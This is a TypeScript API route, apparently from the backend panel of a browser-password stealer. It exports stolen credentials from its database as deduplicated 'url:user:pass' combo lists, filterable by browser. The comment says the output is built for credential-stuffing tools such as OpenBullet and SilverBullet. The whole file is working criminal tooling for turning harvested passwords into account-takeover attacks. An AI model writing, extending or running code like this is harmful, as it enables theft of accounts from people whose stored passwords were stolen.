import { apiUser, unauthorized } from "@/lib/api";
import { db } from "@/lib/db";
import { dataOwnerId } from "@/lib/operator";

export const dynamic = "force-dynamic";

/**
 * Brute-force list: one `url:user:pass` line per credential, the exact shape tools like OpenBullet,
 * SilverBullet and custom checkers read. `?browser=Microsoft Edge` narrows it to one browser build.
 */
export async function GET(req: Request) {
  const user = await apiUser();
  if (!user) return unauthorized();
  const ownerId = await dataOwnerId();
  const url = new URL(req.url);
  const browser = (url.searchParams.get("browser") ?? "").trim().toLowerCase();

  const rows = await db.logEntry.findMany({
    where: { ownerId, category: "passwords" },
    orderBy: { createdAt: "desc" },
    take: 50000,
    select: { data: true },
  });

  const seen = new Set<string>();
  const lines: string[] = [];
  for (const row of rows) {
    const d = row.data as Record<string, unknown>;
    const host = String(d.browser ?? "");
    if (browser && host.toLowerCase() !== browser) continue;
    const site = String(d.url ?? "").trim();
    const username = String(d.username ?? "").trim();
    const password = String(d.password ?? "");
    if (!username || !password || password.startsWith("v10") || password.startsWith("v20")) continue;
    const key = `${site}|${username}|${password}`.toLowerCase();
    if (seen.has(key)) continue;
    seen.add(key);
    lines.push(`${site}:${username}:${password}`);
  }

  const stamp = new Date().toISOString().slice(0, 10);
  return new Response(`\uFEFF${lines.join("\r\n")}\r\n`, {
    headers: {
      "content-type": "text/plain; charset=utf-8",
      "content-disposition": `attachment; filename="emerald-brute-${stamp}.txt"`,
      "cache-control": "no-store",
    },
  });
}
